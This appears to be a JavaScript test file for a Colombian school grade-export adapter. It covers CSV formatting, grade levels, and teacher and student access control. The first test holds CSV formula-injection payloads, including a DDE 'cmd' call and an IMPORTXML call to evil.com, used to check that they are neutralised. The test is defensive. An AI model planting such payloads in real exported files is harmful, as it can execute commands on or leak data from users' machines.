import { describe, it } from 'node:test';
import assert from 'node:assert';
import { ColombianSisAdapter } from '@plataforma/integrations';

describe('T091: Exportación SIS desde BD y neutralización CSV', () => {
  it('1. Protección estricta contra inyección CSV (prefijo \' a =, +, -, @)', () => {
    const maliciousRows = [
      {
        studentDocument: '=cmd|"/C calc"!A0',
        studentName: '+SUM(1+1)',
        subjectCode: '-MIN(5,2)',
        groupName: '@IMPORTXML("http://evil.com")',
        numericScore: 4.8,
        performanceLevel: 'SUPERIOR',
        period: '2026-1'
      }
    ];

    const csv = ColombianSisAdapter.exportToCsv(maliciousRows, { includeDocument: true });

    assert.ok(csv.startsWith('\uFEFF'), 'Debe incluir UTF-8 BOM');
    assert.ok(csv.includes("'=cmd"), 'La celda con = debe quedar neutralizada con \'');
    assert.ok(csv.includes("'+SUM"), 'La celda con + debe quedar neutralizada con \'');
    assert.ok(csv.includes("'-MIN"), 'La celda con - debe quedar neutralizada con \'');
    assert.ok(csv.includes("'@IMPORTXML"), 'La celda con @ debe quedar neutralizada con \'');
  });

  it('2. Formato estándar colombiano: coma decimal y escala Decreto 1290 (SUPERIOR, ALTO, BÁSICO, BAJO)', () => {
    assert.strictEqual(ColombianSisAdapter.getPerformanceLevel(4.8), 'SUPERIOR');
    assert.strictEqual(ColombianSisAdapter.getPerformanceLevel(4.2), 'ALTO');
    assert.strictEqual(ColombianSisAdapter.getPerformanceLevel(3.5), 'BÁSICO');
    assert.strictEqual(ColombianSisAdapter.getPerformanceLevel(2.4), 'BAJO');

    const sampleRows = [
      {
        studentDocument: '1023456789',
        studentName: 'Ana María Torres',
        subjectCode: 'MAT101',
        groupName: 'Grupo A',
        numericScore: 4.8,
        performanceLevel: 'SUPERIOR',
        period: '2026-1'
      }
    ];

    const csv = ColombianSisAdapter.exportToCsv(sampleRows, { includeDocument: true });
    assert.ok(csv.includes('4,8'), 'La nota numérica debe usar coma decimal');
    assert.ok(csv.includes('SUPERIOR'), 'Debe incluir nivel de desempeño');
    assert.ok(csv.includes('Ana María Torres'), 'Debe incluir nombre del estudiante');
  });

  it('3. Mapeo de calificaciones a filas SIS y opción de omitir documento si el tenant no lo exige', () => {
    const rows = [
      {
        studentName: 'Carlos Gómez',
        subjectCode: 'FIS201',
        groupName: 'B',
        numericScore: 3.8,
        performanceLevel: 'BÁSICO',
        period: '2026-1'
      }
    ];

    const csvWithoutDoc = ColombianSisAdapter.exportToCsv(rows, { includeDocument: false });
    const headerLine = csvWithoutDoc.split('\r\n')[0].replace('\uFEFF', '');
    assert.strictEqual(headerLine, 'Estudiante;Materia;Grupo;Nota;Desempeño;Periodo');
    assert.ok(!headerLine.includes('Documento'), 'No debe incluir columna Documento cuando includeDocument es false');
  });

  it('4. Exportación contra BD: docente limitado a sus secciones y registro en audit_events', async () => {
    const { getDbPool, closeDbPool } = await import('../dist/db/pool.js');
    const { assertDisposableDatabase } = await import('./helpers/db.js');
    const { app } = await import('../dist/server.js');
    const { issueTestAccessToken } = await import('./helpers/session-token.js');
    const http = await import('node:http');

    const testDbUrl = process.env.TEST_DATABASE_URL;
    assertDisposableDatabase(testDbUrl);
    const pool = getDbPool();

    const tenantId = 'inst_andina';
    const now = Date.now();
    const teacherId = `usr_doc_sis_${now}`;
    const otherTeacherId = `usr_doc_other_${now}`;
    const studentId = `usr_est_sis_${now}`;
    const section1 = `sec_sis_1_${now}`;
    const section2 = `sec_sis_2_${now}`;
    const subjectId = `sbj_sis_${now}`;
    const periodId = `prd_sis_${now}`;
    const workshopId = `ws_sis_${now}`;
    const assignment1 = `asg_sis_1_${now}`;
    const assignment2 = `asg_sis_2_${now}`;

    // 1. Sembrar estructura académica en BD desechable
    await pool.query(
      `INSERT INTO users (id, tenant_id, email, name, role, provider, status, created_at)
       VALUES ($1, $2, $3, 'Docente SIS 1', 'docente', 'local', 'ACTIVE', $4),
              ($5, $2, $6, 'Docente SIS 2', 'docente', 'local', 'ACTIVE', $4),
              ($7, $2, $8, 'Estudiante SIS', 'estudiante', 'local', 'ACTIVE', $4)
       ON CONFLICT (id) DO NOTHING;`,
      [teacherId, tenantId, `${teacherId}@andina.edu`, now, otherTeacherId, `${otherTeacherId}@andina.edu`, studentId, `${studentId}@andina.edu`]
    );

    await pool.query(
      `INSERT INTO academic_periods (id, tenant_id, name, current, start_date, end_date)
       VALUES ($1, $2, $3, TRUE, $4, $5) ON CONFLICT (tenant_id, name) DO NOTHING;`,
      [periodId, tenantId, `Periodo SIS ${now}`, now - 10000, now + 1000000]
    );

    await pool.query(
      `INSERT INTO faculties (id, tenant_id, name, code)
       VALUES ($1, $2, 'Facultad SIS', $3) ON CONFLICT (id) DO NOTHING;`,
      [`fac_sis_${now}`, tenantId, `F_SIS_${now}`]
    );

    await pool.query(
      `INSERT INTO subjects (id, tenant_id, faculty_id, code, name, credits)
       VALUES ($1, $2, $3, $4, 'Materia SIS', 3) ON CONFLICT (tenant_id, code) DO NOTHING;`,
      [subjectId, tenantId, `fac_sis_${now}`, `SIS_${now}`]
    );

    await pool.query(
      `INSERT INTO class_sections (id, tenant_id, subject_id, group_name, period_id, schedule, teacher_id)
       VALUES ($1, $2, $3, 'Grupo 1', $4, '[]', $5),
              ($6, $2, $3, 'Grupo 2', $4, '[]', $7)
       ON CONFLICT (id) DO NOTHING;`,
      [section1, tenantId, subjectId, periodId, teacherId, section2, otherTeacherId]
    );

    await pool.query(
      `INSERT INTO workshops (id, tenant_id, subject_id, title, status, published_version_number, config)
       VALUES ($1, $2, $3, 'Taller SIS', 'PUBLISHED', 1, '{}') ON CONFLICT (id) DO NOTHING;`,
      [workshopId, tenantId, subjectId]
    );

    await pool.query(
      `INSERT INTO workshop_assignments (id, tenant_id, workshop_id, section_id, published_version_number, weight, is_graded, eval_mode, min_confidence, due_date, status)
       VALUES ($1, $2, $3, $4, 1, 20, TRUE, 'Híbrida', 75, $5, 'PUBLISHED'),
              ($6, $2, $3, $7, 1, 20, TRUE, 'Híbrida', 75, $5, 'PUBLISHED')
       ON CONFLICT (id) DO NOTHING;`,
      [assignment1, tenantId, workshopId, section1, now + 1000000, assignment2, section2]
    );

    await pool.query(
      `INSERT INTO grades (id, tenant_id, assignment_id, student_id, section_id, score, scale, is_published, published_at)
       VALUES ($1, $2, $3, $4, $5, 4.8, '0-5', TRUE, $6),
              ($7, $2, $8, $4, $9, 3.2, '0-5', TRUE, $6)
       ON CONFLICT (tenant_id, student_id, assignment_id) DO UPDATE SET score = EXCLUDED.score, is_published = TRUE;`,
      [`grd_1_${now}`, tenantId, assignment1, studentId, section1, now, `grd_2_${now}`, assignment2, section2]
    );

    const server = http.createServer(app);
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const port = server.address().port;
    const baseUrl = `http://127.0.0.1:${port}`;

    try {
      const teacherToken = await issueTestAccessToken(pool, {
        sub: teacherId,
        tid: tenantId,
        role: 'docente',
        email: `${teacherId}@andina.edu`
      });

      // 1. Docente exporta sin sectionId: solo debe recibir las calificaciones de su sección (section1)
      const resAll = await fetch(`${baseUrl}/api/v1/integrations/sis/export-csv`, {
        headers: { Authorization: `Bearer ${teacherToken}` }
      });
      assert.strictEqual(resAll.status, 200);
      const csvAll = await resAll.text();
      assert.ok(csvAll.includes('4,8'), 'Debe incluir nota 4,8 de su propia sección');
      assert.ok(!csvAll.includes('3,2'), 'No debe incluir notas de la sección 2 que pertenece a otro docente');

      // 2. Docente intenta exportar sección ajena (section2): 404 anti-IDOR
      const resOther = await fetch(`${baseUrl}/api/v1/integrations/sis/export-csv?sectionId=${section2}`, {
        headers: { Authorization: `Bearer ${teacherToken}` }
      });
      assert.strictEqual(resOther.status, 404, 'Intentar exportar sección ajena debe responder 404');

      // 3. Estudiante intenta exportar: 403 Forbidden
      const studentToken = await issueTestAccessToken(pool, {
        sub: studentId,
        tid: tenantId,
        role: 'estudiante',
        email: `${studentId}@andina.edu`
      });
      const resStudent = await fetch(`${baseUrl}/api/v1/integrations/sis/export-csv`, {
        headers: { Authorization: `Bearer ${studentToken}` }
      });
      assert.strictEqual(resStudent.status, 403, 'Estudiante no tiene permiso export:sis');

      // 4. Verificar evento de auditoría en audit_events
      const auditRes = await pool.query(
        `SELECT id, actor_id, action, entity FROM audit_events WHERE tenant_id = $1 AND actor_id = $2;`,
        [tenantId, teacherId]
      );
      assert.ok(auditRes.rowCount > 0, 'Debe haberse registrado un evento en audit_events');
      assert.strictEqual(auditRes.rows[0].action, 'EXPORT_SIS_GRADES');
    } finally {
      server.close();
    }
  });
});
